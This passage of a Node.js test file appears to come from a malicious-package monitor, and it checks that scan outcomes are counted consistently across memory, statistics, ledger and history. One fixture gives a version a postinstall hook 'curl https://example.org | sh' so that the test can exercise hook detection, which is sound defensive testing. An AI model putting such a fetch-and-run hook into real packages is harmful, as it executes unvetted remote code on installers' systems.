'use strict';

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const assert = require('node:assert/strict');
const { isDeepStrictEqual } = require('node:util');
const { execFile, execFileSync } = require('node:child_process');
const { asyncTest } = require('../test-utils');

const finding = (type, severity, file = 'index.js') => ({ type, severity, file, message: type, rule_id: type });
const LOW = [finding('env_access', 'LOW')];
const PASSIVE = [finding('dynamic_require', 'LOW'), finding('lifecycle_script', 'LOW', 'package.json')];
const BUNDLED = [finding('env_access', 'HIGH', 'yarn.js')];
const ALERT = [finding('env_access', 'HIGH'), finding('dangerous_exec', 'CRITICAL')];

// Answers of the scan worker, by package version. A string is an error.
const ANSWERS = {
  '1.0.0': { threats: [] }, '1.0.1': { threats: [], partial: true },
  '1.1.0': { threats: LOW }, '1.1.1': { threats: LOW, partial: true },
  '1.2.0': { threats: BUNDLED }, '1.2.1': { threats: BUNDLED, partial: true },
  '1.3.0': { threats: PASSIVE }, '1.3.1': { threats: PASSIVE, partial: true },
  '1.4.0': { threats: ALERT, score: 60 }, '1.4.1': { threats: ALERT, score: 60, partial: true },
  '1.5.0': { threats: ALERT, score: 60, cleared: true }, '1.5.1': { threats: ALERT, score: 60, cleared: true, partial: true },
  '2.0.0': 'Static scan timeout after 45s', '2.0.1': 'ERR_WORKER_OUT_OF_MEMORY', '2.0.2': 'WORKER_HEAP_WATERMARK', '2.0.3': 'anything else'
};
const WORKER = `
  const { parentPort, workerData } = require('node:worker_threads'), answers = ${JSON.stringify(ANSWERS)};
  const a = answers[require('node:fs').readFileSync(require('node:path').join(workerData.extractedDir, 'answer'), 'utf8')];
  if (typeof a === 'string') parentPort.postMessage({ type: 'error', message: a });
  else {
    const n = s => a.threats.filter(t => t.severity === s).length;
    if (workerData.scanContext.extractionFindings) a.partial = true; // as the real scan does
    const data = { threats: a.threats, analysis: { incomplete: a.partial ? [{ component: 'moduleGraph', reason: 'timeout' }] : [] },
      summary: { total: a.threats.length, critical: n('CRITICAL'), high: n('HIGH'), medium: n('MEDIUM'), low: n('LOW'), riskScore: a.score || 0,
        riskLevel: a.score ? 'HIGH' : 'SAFE', analysisStatus: a.partial ? 'INCONCLUSIVE' : 'COMPLETE' } };
    parentPort.postMessage({ type: 'result', data });
    // PyPI: asked again for the second pass, as the real worker is. It finds the same thing, and leaves a trace.
    if (workerData.keep) parentPort.once('message', order => {
      if (order.type !== 'again') return;
      require('node:fs').appendFileSync(__filename + '.again', 'x');
      parentPort.postMessage({ type: 'again', data });
    });
  }`;

// Runs in its own process: the real queue and counters, with the worker above.
const DRIVER = `
  const fs = require('node:fs'), path = require('node:path'), dir = process.argv[1];
  const src = f => require(path.resolve('src', f));
  src('monitor/state').getParisHour = () => 12; // no daily report before 8 o'clock
  // Small archives are extracted in this thread, with this limit. The extraction pool keeps the real one.
  if (process.env.SMALL_ARCHIVES) src('shared/constants').MAX_EXTRACTED_SIZE = 8e6;
  const realDownload = src('shared/download').downloadToFile;
  let download = async (url, dest) => fs.copyFileSync(path.join(dir, url.match(/one-pkg-(.+)\\.tgz/)[1] + '.tgz'), dest);
  src('shared/download').downloadToFile = (url, dest) => download(url, dest);
  // Only one clean sample in a hundred is written: count the calls.
  const samples = []; src('ml/jsonl-writer').appendRecord = r => { samples.push(r); };
  const quick = src('monitor/quick-scan'), quickScan = quick.quickScan; let quickFails = false;
  quick.quickScan = async dir => { if (quickFails) throw new Error('quick scan'); return quickScan(dir); };
  const state = src('monitor/state'), ingestion = src('monitor/ingestion');
  const sha = v => 'sha512-' + require('node:crypto').createHash('sha512').update(fs.readFileSync(path.join(dir, v + '.tgz'))).digest('base64');
  const url = v => 'https://registry.npmjs.org/one-pkg/-/one-pkg-' + v + '.tgz';
  const versions = ${JSON.stringify(Object.keys(ANSWERS))};
  let hook = null;          // the last publication, with an install hook the previous one did not have
  const shown = () => hook ? versions.slice(0, versions.indexOf(hook) + 1) : versions;
  ingestion._deps.httpsGet = async () => JSON.stringify({ name: 'one-pkg', 'dist-tags': { latest: shown().at(-1) },
    time: { created: '2020-01-01T00:00:00Z', ...Object.fromEntries(shown().map((v, i) => [v, new Date(Date.UTC(2026, 0, i + 1)).toISOString()])) },
    versions: Object.fromEntries(shown().map(v => [v, { name: 'one-pkg', version: v, scripts: v === hook ? { postinstall: 'curl https://example.org | sh' } : {}, dist: { tarball: url(v), integrity: sha(v) } }])) });
  require('node:https').request = () => { throw new Error('no network'); };
  globalThis.fetch = async () => new Response(JSON.stringify({ downloads: 5, total: 2 }));
  // The language model review, in its active mode: it clears the 1.5.x.
  const review = src('ml/llm-detective'); review.isLlmEnabled = () => true; review.getLlmMode = () => 'active';
  review.investigatePackage = async (d, r, p) => p.version.startsWith('1.5.') ? { verdict: 'benign', confidence: 0.99 } : null;
  // A sandbox that ends as asked: 'none' (no result in time), 'nothing', 'found', or 'stopped' before its first run.
  let box = null; const sandbox = src('sandbox/index'); sandbox.tryAcquireSandboxSlot = () => true;
  let during = null;        // called while the sandbox runs
  let ran = 0;
  sandbox.runSandbox = async () => { if (during) await during(); if (box !== 'stopped') ran++; return ({ stopped: { score: 0, severity: 'CLEAN', findings: [], all_runs: [] }, none: { score: -1, severity: 'INCONCLUSIVE', inconclusive: true, findings: [], all_runs: [{}] }, nothing: { score: 0, severity: 'CLEAN', findings: [], all_runs: [{}] },
    low: { score: 10, severity: 'LOW', findings: [], all_runs: [{}] },
    found: { score: 50, severity: 'HIGH', findings: [{ type: 'x', detail: 'x' }], all_runs: [{}] } })[box]; };
  // The limit of a whole scan is reached when asked, not after five minutes.
  let expire; const timer = globalThis.setTimeout, sleep = ms => new Promise(r => timer(r, ms));
  globalThis.setTimeout = (f, ms, ...a) => { if (ms === 300_000) expire = f; return timer(f, ms, ...a); };
  // A training sample that cannot be built.
  let unbuilt = false; const features = src('ml/feature-extractor'), build = features.buildTrainingRecord;
  features.buildTrainingRecord = (...a) => { if (unbuilt) throw new Error('no sample'); return build(...a); };
  const q = src('monitor/queue');
  const stats = { errorsByType: { http_error: 0, other: 0, static_timeout: 0 }, scanned: 0, clean: 0, incomplete: 0, suspect: 0, totalTimeMs: 0, errors: 0,
    suspectByTier: { t1: 0, t1a: 0, t1b: 0, t2: 0, t3: 0 }, lastReportTime: Date.now(), lastDailyReportDate: state.getParisDateString() };
  const counts = o => ({ ...o });
  const less = (a, b) => Object.fromEntries(Object.keys(a).filter(k => typeof a[k] === 'number' && k !== 'fp_rate' && a[k] !== (b[k] || 0)).map(k => [k, a[k] - (b[k] || 0)]));
  // The scans run as in the monitor, with its own history.
  const waiting = [], runtime = src('monitor/npm-reader-runtime');
  fs.writeFileSync(path.join(dir, 'seq.json'), '{"lastSeq":1}');
  const owner = runtime.attach({ npmLastSeq: 1 }, waiting, stats, { env: { MUADDIB_SCAN_HISTORY: '1' }, file: path.join(dir, 'seq.json'), policy: null, history: { freeBytes: () => 1e15 } });
  const written = () => { owner.history.tick(); const d = path.join(dir, 'scan-history');
    return fs.readdirSync(d).sort().flatMap(f => fs.readFileSync(path.join(d, f), 'utf8').trim().split('\\n').map(l => JSON.parse(l))).filter(r => r.k === 's'); };
  const run = (item, seen = new Set()) => runtime.runTask(waiting, item, () => q.processQueueItem(item, stats, [], seen, new Map(), waiting, !!box));
  const scan = async (version, more = {}, play = run) => {
    const lines = state.loadScanLedger().length, rows = written().length, rolled = state.computeLedgerRollup(null).headline;
    const before = { tiers: counts(stats.suspectByTier), memory: counts(stats), all: state.loadScanStats().stats, day: state.loadScanStats().daily.at(-1) || {} };
    const item = { name: 'one-pkg', version, ecosystem: 'npm', tarballUrl: url(version), integrity: sha(version), ...more };
    ran = 0;
    await play(item);
    const after = state.loadScanStats(), e = state.loadScanLedger().at(-1) || {};
    const memory = less(stats, before.memory);
    const training = samples.splice(0).length;
    const places = { memory: less(src('monitor/scan-buckets').runningCounts(stats), src('monitor/scan-buckets').runningCounts(before.memory)),
      ledger: less(state.computeLedgerRollup(null).headline, rolled),
      tiers: less(stats.suspectByTier, before.tiers), 'ledger tiers': less(state.computeLedgerRollup(null).headline.byTier, rolled.byTier) };
    for (const [k, a, b] of [['all time', after.stats, before.all], ['day', after.daily.at(-1) || {}, before.day]]) {
      const { sandbox, ...now } = src('monitor/scan-buckets').storedCounts(a), { sandbox: _, ...was } = src('monitor/scan-buckets').storedCounts(b); places[k] = less(now, was);
    }
    const said = { sandbox: ran ? 'run' : 'none', lines: state.loadScanLedger().slice(lines).map(l => l.sandbox) };
    places.lines = state.loadScanLedger().slice(lines).map(l => [l.outcome, l.score ?? null]); places.history = written().slice(rows).map(l => [l.out, l.score]);
    return { places, said, failure: item._scanFailure, failures: memory.errors || 0, source: e.source, tiers: less(stats.suspectByTier, before.tiers), outcome: e.outcome, status: e.analysisStatus, training, all: less(after.stats, before.all), day: less(after.daily.at(-1) || {}, before.day),
      memory: Object.fromEntries(['scanned', 'clean', 'incomplete', 'suspect'].map(k => [k, memory[k] || 0])) };
  };
  (async () => { const out = await (async () => { SCENARIO })(); console.log('CASES ' + JSON.stringify(out)); process.exit(0); })()
    .catch(e => { console.error(e); process.exit(1); });
`;

function drive(scenario, more = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-outcomes-'));
  for (const v of Object.keys(ANSWERS)) {
    fs.mkdirSync(path.join(dir, v, 'package'), { recursive: true });
    fs.writeFileSync(path.join(dir, v, 'package/package.json'), JSON.stringify({ name: 'one-pkg', version: v }));
    fs.writeFileSync(path.join(dir, v, 'package/answer'), v);
    execFileSync('tar', ['czf', path.join('..', v + '.tgz'), 'package'], { cwd: path.join(dir, v) });
  }
  fs.writeFileSync(path.join(dir, 'worker.js'), WORKER);
  const env = { ...process.env, MUADDIB_DATA_DIR: dir, MUADDIB_TARBALL_CACHE_DIR: path.join(dir, 'cache'), MUADDIB_NPM_CACHE_DIR: '',
    MUADDIB_SCAN_LEDGER_FILE: path.join(dir, 'ledger.jsonl'), MUADDIB_LOG_DIR: path.join(dir, 'logs'), MUADDIB_WEBHOOK_URL: '', MUADDIB_TRIAGE_MODE: 'off',
    MUADDIB_EVAL_SAMPLE_RATE: '0', MUADDIB_ARCHIVE_DIR: path.join(dir, 'archive'), MUADDIB_SCAN_WORKER_PATH: path.join(dir, 'worker.js'),
    MUADDIB_MONITOR_TEMPORAL: 'false', MUADDIB_MONITOR_TEMPORAL_AST: 'false', MUADDIB_MONITOR_TEMPORAL_PUBLISH: 'false', MUADDIB_MONITOR_TEMPORAL_MAINTAINER: 'false', ...more };
  if (more.MUADDIB_MONITOR_TEMPORAL) delete env.MUADDIB_NO_REGISTRY_FETCH;
  return new Promise((resolve, reject) => {
    execFile(process.execPath, ['-e', DRIVER.replace('SCENARIO', () => scenario), dir], { encoding: 'utf8', timeout: 90000, env }, (err, stdout, stderr) => {
      fs.rmSync(dir, { recursive: true, force: true });
      const m = /^CASES (.+)$/m.exec(stdout || '');
      if (m) resolve(JSON.parse(m[1])); else reject(new Error((err && err.message) + '\n' + stdout + stderr));
    });
  });
}

// Scans that the four places do not count alike yet, and what each one says. Remove a case once it is corrected.
const once = bucket => ({ scanned: 1, [bucket]: 1 });
const NOT_ALIKE = {
  // The signal comes after the verdict: the statistics count the scan twice, the ledger and the history keep the first result.
  'temporal, full': { memory: once('suspect'), 'all time': { scanned: 2, incomplete: 1, suspect: 1 }, ledger: once('incomplete') },
  'temporal, partial': { memory: once('suspect'), 'all time': { scanned: 2, incomplete: 1, suspect: 1 }, ledger: once('incomplete') },
  'temporal, passive': { memory: once('suspect'), 'all time': { scanned: 2, clean: 1, suspect: 1 }, ledger: once('clean') },
  // A first publication with something found by the sandbox alone: the statistics count a suspect, then a confirmed one.
  'sandbox, first, found': { memory: once('suspect'), 'all time': { scanned: 2, suspect: 2 }, ledger: once('suspect') },
  'other paths, first, low': { memory: once('suspect'), 'all time': { scanned: 2, suspect: 2 }, ledger: once('suspect') },
  // The limit of the scan is reached during the download: the error is written after the end of the task, and twice in the memory.
  'other paths, limit': { failures: 2, 'all time': once('errors'), ledger: once('errors'), history: [[null, null]] },
  // The same version again: not scanned, but the history has one more line.
  'other paths, again': { memory: once('clean'), ledger: once('clean'), history: [['clean', 0], [null, null]] },
  // The daily report resets the memory while a suspect is in the sandbox: its second half is counted as an error.
  'other paths, report': { memory: once('errors'), 'all time': once('suspect'), ledger: once('suspect') },
  // Tier 3 is counted in the memory; its ledger line is not a suspect and has no tier count.
  'seen, 1.3.0': { tiers: { t3: 1 }, 'ledger tiers': {} },
  'seen, 1.3.1': { tiers: { t3: 1 }, 'ledger tiers': {} },
  // An archive that is not the one of the release: an error everywhere, but not in the counter of failures.
  'sandbox, other content': { failures: 0, memory: once('errors'), ledger: once('errors') },
  'sandbox, first, other content': { failures: 0, memory: once('errors'), ledger: once('errors') },
  // Given up after three interruptions: an error in the ledger only.
  'interrupted, given up': { memory: {}, 'all time': {}, ledger: once('errors'), history: [] }
};

module.exports = async function scanOutcomeTests() {
  const each = list => `const out = {}; for (const v of ${JSON.stringify(list)}) out[v] = await scan(v); return out;`;
  const [seen, large, refused, damaged, unbuilt, boxed, temporal, others, interrupted, shown] = await Promise.all([
    drive(each(Object.keys(ANSWERS))),
    drive(`const large = { unpackedSize: 20 * 1024 * 1024 }; const read = await scan('1.0.0', large);
      quickFails = true;
      return { read, unread: await scan('1.0.1', large), alerted: await scan('1.4.0', { unpackedSize: 5 }) };`),
    // Archives over the limit: known from the registry, once received, refused while received, refused when opened.
    drive(`const out = { announced: await scan('1.0.0', { unpackedSize: 60 * 1024 * 1024 }) };
      download = async (url, dest) => { fs.writeFileSync(dest, ''); fs.truncateSync(dest, 51 * 1024 * 1024); }; out.received = await scan('1.0.1');
      // The real download, from a server that announces too much or sends too much.
      download = realDownload; const https = require('node:https'), { PassThrough } = require('node:stream');
      const serve = (headers, bytes) => { https.get = (url, options, done) => { const req = new (require('node:events'))(); req.destroy = () => {};
        setImmediate(() => { const res = Object.assign(new PassThrough(), { statusCode: 200, headers }); done(res); res.on('error', () => {}); res.end(Buffer.alloc(bytes)); }); return req; }; };
      serve({ 'content-length': '60000000' }, 0); out.stopped = await scan('1.1.0');
      serve({}, 51 * 1024 * 1024); out['stopped on the way'] = await scan('1.1.0');
      const Zip = require('adm-zip'), zip = new Zip(); zip.addFile('one.txt', Buffer.alloc(51 * 1024 * 1024)); const wheel = path.join(dir, 'one.whl'); zip.writeZip(wheel);
      download = async (url, dest) => fs.copyFileSync(wheel, dest);
      out.opened = await scan('1.1.1', { ecosystem: 'pypi', tarballUrl: 'https://files.pythonhosted.org/one_pkg-1.1.1-py3-none-any.whl', integrity: null });
      // Archives that pass the limit once decompressed. An sdist declares its size at its end; the second one goes through the extraction pool.
      const { execFileSync } = require('node:child_process'), { randomBytes } = require('node:crypto');
      const packed = (name, ...parts) => { const d = path.join(dir, name, 'one_pkg-1.1.0'); fs.mkdirSync(d, { recursive: true }); fs.writeFileSync(path.join(d, 'package.json'), '{}');
        fs.writeFileSync(path.join(d, 'PKG-INFO'), 'Metadata-Version: 2.1\\nName: one-pkg\\nVersion: 1.1.0\\n'); fs.writeFileSync(path.join(dir, name, 'answer'), '1.0.0');
        parts.forEach((p, i) => fs.writeFileSync(path.join(d, 'z' + i), p)); execFileSync('tar', ['czf', name + '.tgz', '-C', name, 'answer', ...['PKG-INFO', 'package.json', ...parts.keys().map(i => 'z' + i)].map(f => 'one_pkg-1.1.0/' + f)], { cwd: dir }); return path.join(dir, name + '.tgz'); };
      const says = (n, file) => { const b = fs.readFileSync(file); b.writeUInt32LE(n, b.length - 4); fs.writeFileSync(file, b); return file; };
      const cut = file => { const b = fs.readFileSync(file).subarray(0, 1e5); b.writeUInt32LE(0x7fffffff, b.length - 4); fs.writeFileSync(file, b); return file; };
      const pooled = path.join(dir, 'pooled.whl'), large = new Zip(); large.addFile('a', randomBytes(2e6)); large.addFile('b', Buffer.alloc(51 * 1024 * 1024)); large.writeZip(pooled);
      for (const [k, file, eco] of [['npm archive', packed('big', Buffer.alloc(9e6)), 'npm'], ['sdist', packed('lie', Buffer.alloc(9e6)), 'pypi'],
        ['sdist that says little', says(100, packed('little', Buffer.alloc(9e6))), 'pypi'], ['wheel, pool', pooled, 'pypi'],
        // Small, whatever its last bytes say.
        ['small, says a lot', says(0x7fffffff, packed('said', 'x')), 'pypi'], ['small, cut', cut(packed('cut', randomBytes(2e5))), 'pypi']]) {
        download = async (url, dest) => fs.copyFileSync(file, dest);
        out[k] = await scan('1.1.0', { ecosystem: eco, integrity: eco === 'pypi' ? 'sha256-' + require('node:crypto').createHash('sha256').update(fs.readFileSync(file)).digest('base64') : null, ...(eco === 'pypi' && { tarballUrl: 'https://files.pythonhosted.org/one_pkg-1.1.0' + (file === pooled ? '-py3-none-any.whl' : '.tar.gz') }) });
      }
      return out;`, { SMALL_ARCHIVES: '1', MUADDIB_INLINE_EXTRACT_MB: '1' }),
    drive(`const zlib = require('node:zlib'), out = {}, sent = []; q._deps.sendWebhook = async (u, p) => { sent.push(p.embeds[0].title); };
      fs.writeFileSync(path.join(dir, '1.0.0/package/last'), require('node:crypto').randomBytes(20000));
      fs.writeFileSync(path.join(dir, '1.0.0/package/PKG-INFO'), 'Metadata-Version: 2.1\\nName: one-pkg\\nVersion: 1.0.0\\n');
      const tar = require('node:child_process').execFileSync('tar', ['cf', '-', ...['package.json', 'answer', 'PKG-INFO', 'last'].map(f => 'package/' + f)], { cwd: path.join(dir, '1.0.0') });
      const gz = zlib.gzipSync(tar), last = tar.lastIndexOf('ustar') - 257;
      for (const [k, b] of [['whole', gz], ['header', zlib.gzipSync(tar.subarray(0, last + 100))], ['data', gz.subarray(0, gz.length - 4)], ['half', gz.subarray(0, gz.length - 10000)]]) for (const eco of ['npm', 'pypi']) {
        const trace = path.join(dir, 'worker.js.again'); fs.rmSync(trace, { force: true });
        download = async (url, dest) => fs.writeFileSync(dest, b); sent.length = 0;
        const hash = a => a + '-' + require('node:crypto').createHash(a).update(b).digest('base64');
        const r = await scan('1.0.0', { ecosystem: eco, isIOCMatch: true, integrity: hash(eco === 'npm' ? 'sha512' : 'sha256'), ...(eco === 'pypi' && { tarballUrl: 'https://files.pythonhosted.org/one_pkg-1.0.0.tar.gz' }) });
        out[k + ', ' + eco] = { ...r, sent: [...sent], again: fs.existsSync(trace) };
      }
      return out;`, { MUADDIB_WEBHOOK_URL: 'https://discord.com/api/webhooks/1/x' }),
    drive(`unbuilt = true; ${each(['1.0.0', '1.0.1', '1.1.0', '1.4.0', '1.4.1', '1.5.0'])}`),
    drive(`const out = { 'other content': await scan('1.0.0', { integrity: sha('1.1.0') }) }; for (box of ['none', 'nothing', 'found']) { out[box] = await scan('1.4.0'); out['first, ' + box] = await scan('1.0.0', { firstPublish: true, _cacheTrigger: { shouldCache: true, reason: 'first_publish', retentionDays: 1 } }); }
      box = 'nothing'; out['first, other content'] = await scan('1.0.0', { integrity: sha('1.1.0'), firstPublish: true, _cacheTrigger: { shouldCache: true, reason: 'first_publish', retentionDays: 1 } }); out.cleared = await scan('1.5.0');
      box = 'stopped'; out.stopped = await scan('1.4.0'); return out;`),
    drive(`hook = '1.0.0'; versions.splice(0, 0, '0.9.0'); fs.copyFileSync(path.join(dir, '1.0.0.tgz'), path.join(dir, '0.9.0.tgz'));
      const full = await scan('1.0.0'); hook = '1.0.1'; const partial = await scan('1.0.1'); hook = '1.3.0'; return { full, partial, passive: await scan('1.3.0') };`,
    { MUADDIB_MONITOR_TEMPORAL: 'true' }),
    drive(`const out = {}, d = download;
      out.again = await scan('1.0.0', {}, async item => { const seen = new Set(); await run({ ...item }, seen); await run({ ...item }, seen); });
      download = async (...a) => { expire(); await sleep(300); return d(...a); };
      out.limit = await scan('1.1.0', {}, async item => { await run(item); for (let i = 0; i < 50 && !state.loadScanLedger().some(l => l.version === '1.1.0'); i++) await sleep(100); });
      download = d; box = 'low';
      out['first, low'] = await scan('1.0.0', { firstPublish: true, _cacheTrigger: { shouldCache: true, reason: 'first_publish', retentionDays: 1 } });
      // As after a restart: the memory starts again from zero.
      for (const k of ['scanned', 'clean', 'incomplete', 'suspect', 'errors']) stats[k] = 0;
      box = 'nothing'; during = () => src('monitor/webhook').sendDailyReport(stats, [], new Set(), new Map());
      out.report = await scan('1.4.0'); return out;`),
    // The scan worker never answers and is stopped each time.
    drive(`fs.writeFileSync(path.join(dir, 'worker.js'), "require('fs').writeFileSync(" + JSON.stringify(path.join(dir, 'started')) + ", 'x'); setInterval(() => {}, 1000)");
      return { 'given up': await scan('1.0.0', {}, async item => {
        owner.reader.defer(item);
        for (let i = 0; i < 4; i++) {
          owner.reader.drain(); const next = waiting.shift(); if (!next) break;
          const end = run(next); while (!fs.existsSync(path.join(dir, 'started'))) await sleep(20);
          fs.rmSync(path.join(dir, 'started')); q.terminateAllWorkers(); await end;
        }
      }) };`),
    // One scan of every kind, then every place that shows the counts.
    drive(`for (const v of ['1.0.0', '1.0.1', '1.3.0', '1.4.1', '1.5.0', '2.0.0', '2.0.1', '2.0.2', '2.0.3']) await scan(v);
      await scan('1.0.0', { unpackedSize: 20 * 1024 * 1024 }); await scan('1.0.0', { integrity: sha('1.1.0') });
      await scan('1.0.0', { unpackedSize: 60 * 1024 * 1024 });
      for (box of ['none', 'nothing', 'found']) await scan('1.4.0');
      const web = src('monitor/webhook'), fields = e => Object.fromEntries(e.embeds[0].fields.map(f => [f.name, f.value]));
      const numbers = (...v) => v.map(x => parseInt(x, 10)), pick = f => numbers(f.Scanned || f['Packages Scanned'], f.Clean, f.Incomplete, f.Suspects, f.Errors);
      const feed = src('runtime/monitor-feed'), names = ['scanned', 'clean', 'incomplete', 'suspect', 'errors'], of = o => names.map(k => o[k === 'scanned' && 'total_scanned' in o ? 'total_scanned' : k]);
      const rollup = state.computeLedgerRollup(null);
      state.saveDailyStats(stats, []); const back = { suspectByTier: {}, errorsByType: {} }; state.loadDailyStats(back, []);
      const cli = (...a) => require('node:child_process').execFileSync(process.execPath, ['bin/muaddib.js', ...a], { encoding: 'utf8' });
      const whole = cli('stats'), line = name => numbers(new RegExp('^  ' + name + ': +(\\\\d+)', 'm').exec(whole)?.[1])[0];
      const live = JSON.parse(cli('fpr-live', '--json')), today = feed.buildMonitorDaily().today;
      return { places: { ledger: of(rollup.headline), report: pick(fields(web.buildDailyReportEmbed(stats, [], rollup))), 'report without a ledger': pick(fields(web.buildDailyReportEmbed(stats, [], null))),
          'manual report': pick(fields(web.buildReportEmbedFromDisk())), 'page, today': of({ ...today, errors: today.failedScans }), 'page, 7 days': of(feed.buildMonitorWindow('7d').totals),
          'page, one day': of(feed.buildMonitorWindow('7d').byDay.at(-1)), 'page, all': of(feed.buildMonitorAll().allTime),
          stats: ['Total scanned', 'Clean', 'Incomplete', 'Suspect', 'Errors'].map(line), 'stats --daily': cli('stats', '--daily').trim().split('\\n').at(-1).trim().split(/ +/).slice(1, 6).map(Number) },
        back: back.incomplete, whole, live: [live.lifetime.suspectRate, live.trend.at(-1).suspectRate, live.recentWindow.byOutcome.suspect / live.recentWindow.scanned] };`)
  ].map(p => p.then(value => ({ value }), error => ({ error }))));
  const check = (title, from, verify) => asyncTest('SCAN OUTCOMES: ' + title, async () => {
    if (from.error) throw from.error;
    verify(from.value);
  });
  // The all-time and the daily counters name two of them differently.
  const counted = (r, all, day = all) => {
    assert.deepEqual(r.all, { total_scanned: 1, ...all });
    assert.deepEqual(r.day, { scanned: 1, ...day });
  };

  await check('a complete scan without an alert is clean', seen, r => {
    for (const v of ['1.0.0', '1.1.0', '1.2.0']) {
      assert.deepEqual([r[v].outcome, r[v].status, r[v].training, r[v].memory], ['clean', undefined, 1, { scanned: 1, clean: 1, incomplete: 0, suspect: 0 }], v);
      counted(r[v], { clean: 1 });
    }
    assert.deepEqual([r['1.3.0'].outcome, r['1.3.0'].training], ['clean', 1]);
    counted(r['1.3.0'], { clean: 1 });
    assert.deepEqual(r['1.3.0'].memory, { scanned: 1, clean: 1, incomplete: 0, suspect: 0 });
  });
  await check('an inconclusive scan without an alert is incomplete, never clean', seen, r => {
    for (const v of ['1.0.1', '1.1.1', '1.2.1']) {
      assert.deepEqual([r[v].outcome, r[v].status, r[v].training, r[v].memory], ['incomplete', 'INCONCLUSIVE', 0, { scanned: 1, clean: 0, incomplete: 1, suspect: 0 }], v);
      counted(r[v], { incomplete: 1 });
    }
    assert.deepEqual([r['1.3.1'].outcome, r['1.3.1'].training], ['incomplete', 0]);
    counted(r['1.3.1'], { incomplete: 1 });
    assert.deepEqual(r['1.3.1'].memory, { scanned: 1, clean: 0, incomplete: 1, suspect: 0 });
  });
  await check('an inconclusive scan with an alert stays an alert', seen, r => {
    for (const v of ['1.4.0', '1.4.1']) {
      assert.deepEqual([r[v].outcome, r[v].training, r[v].memory], ['suspect', 1, { scanned: 1, clean: 0, incomplete: 0, suspect: 1 }], v);
      counted(r[v], { suspect: 1 });
    }
    assert.deepEqual([r['1.4.0'].status, r['1.4.1'].status], [undefined, 'INCONCLUSIVE']);
  });
  await check('a suspect cleared by the review is counted once, clean only when the scan is complete', seen, r => {
    assert.deepEqual([r['1.5.0'].outcome, r['1.5.0'].memory], ['llm_benign', { scanned: 1, clean: 1, incomplete: 0, suspect: 0 }]);
    counted(r['1.5.0'], { clean: 1 });
    assert.deepEqual([r['1.5.1'].outcome, r['1.5.1'].memory], ['incomplete', { scanned: 1, clean: 0, incomplete: 1, suspect: 0 }]);
    counted(r['1.5.1'], { incomplete: 1 });
    for (const v of ['1.5.0', '1.5.1']) assert.deepEqual(r[v].tiers, {}, v);
  });
  await check('a failed scan is counted once, as an error everywhere', seen, r => {
    assert.equal(r['2.0.0'].outcome, 'static_timeout');
    for (const v of ['2.0.1', '2.0.2', '2.0.3']) assert.equal(r[v].outcome, 'error', v);
    for (const v of ['2.0.0', '2.0.1', '2.0.2', '2.0.3']) counted(r[v], { errors: 1 });
    for (const v of ['2.0.0', '2.0.1', '2.0.2', '2.0.3']) assert.equal(r[v].memory.suspect, 0);
  });
  await check('a large package read in part is incomplete', large, r => {
    for (const k of ['read', 'unread']) {
      assert.deepEqual([r[k].outcome, r[k].memory], ['size_skip', { scanned: 1, clean: 0, incomplete: 1, suspect: 0 }], k);
      counted(r[k], { incomplete: 1 });
    }
    assert.equal(r.alerted.outcome, 'suspect');
  });
  await check('an archive too large to be read is incomplete, and in the ledger', refused, r => {
    for (const k of ['announced', 'received', 'stopped', 'stopped on the way', 'opened', 'npm archive', 'sdist', 'sdist that says little', 'wheel, pool']) {
      assert.deepEqual([r[k].outcome, r[k].source, r[k].memory], ['size_skip', 'archive_too_large', { scanned: 1, clean: 0, incomplete: 1, suspect: 0 }], k);
      counted(r[k], { incomplete: 1 });
      // Not a failure of the monitor, but the package still has no verdict.
      assert.equal(r[k].failures, 0, k);
      assert.ok(r[k].failure, k);
    }
  });
  await check('an archive that stops too early is incomplete, never clean', damaged, r => {
    for (const eco of ['npm', 'pypi']) {
      assert.deepEqual([r['whole, ' + eco].outcome, r['whole, ' + eco].sent], ['clean', []], eco);
      for (const k of ['whole, ', 'header, ', 'data, ', 'half, ']) assert.equal(r[k + eco].again, eco === 'pypi', 'second pass: ' + k + eco);
      for (const k of ['header, ' + eco, 'data, ' + eco, 'half, ' + eco]) {
        assert.deepEqual([r[k].outcome, r[k].memory], ['incomplete', { scanned: 1, clean: 0, incomplete: 1, suspect: 0 }], k);
        counted(r[k], { incomplete: 1 });
      }
    }
  });
  await check('a known malicious package whose compressed data is cut keeps its alert', damaged, r => {
    for (const k of ['data, npm', 'data, pypi', 'half, npm', 'half, pypi']) assert.deepEqual(r[k].sent.map(t => /Known Malicious Package/.test(t)), [true], k);
  });
  await check('a small archive is never one too large, whatever size it declares', refused, r => {
    const of = k => [r[k].outcome, r[k].source === 'archive_too_large'];
    assert.deepEqual({ says: of('small, says a lot'), cut: of('small, cut') }, { says: ['incomplete', false], cut: ['incomplete', false] }); // read, and nothing found by the worker above
  });
  await check('every place shows the same counts, and they add up to the total', shown, r => {
    for (const [place, counts] of Object.entries(r.places)) {
      assert.deepEqual(counts, [15, 3, 3, 4, 5], place);
      assert.equal(counts[0], counts.slice(1).reduce((a, b) => a + b), place);
    }
    assert.equal(r.back, 3);
    assert.match(r.whole, /confirmed by the sandbox: +1\n/);
    assert.doesNotMatch(r.whole, /Not classified/);
    assert.deepEqual(new Set(r.live), new Set([r.live[2]]));
  });
  const cases = Object.entries({ seen, large, refused, damaged, temporal, 'without a sample': unbuilt, sandbox: boxed, 'other paths': others, interrupted })
    .flatMap(([group, from]) => from.error ? [[group, from]] : Object.entries(from.value).map(([k, r]) => [group + ', ' + k, r]));
  await check('each scan is counted once, with the same result in memory, the statistics, the ledger and the history', { value: cases }, list => {
    const wrong = {};
    for (const [name, r] of list) {
      if (r.error) throw r.error;
      const p = { ...r.places, failures: r.failures }, one = Object.keys(p.memory).length === 2 && Object.values(p.memory).every(n => n === 1) && p.memory.scanned === 1;
      const alike = ['all time', 'day', 'ledger'].every(k => isDeepStrictEqual(p[k], p.memory));
      if (!one || !alike || p.failures !== (p.memory.errors || 0) || !isDeepStrictEqual(p.tiers, p['ledger tiers']) || p.lines.length !== 1 || !isDeepStrictEqual(p.lines, p.history)) wrong[name] = p;
    }
    for (const [name, says] of Object.entries(NOT_ALIKE)) {
      assert.ok(wrong[name], name + ' is now counted alike: remove it from NOT_ALIKE');
      for (const [place, counts] of Object.entries(says)) assert.deepEqual(wrong[name][place], counts, name + ', ' + place);
      delete wrong[name];
    }
    assert.deepEqual(wrong, {});
  });
  await check('the ledger says that the sandbox ran exactly when it did', { value: cases }, list => {
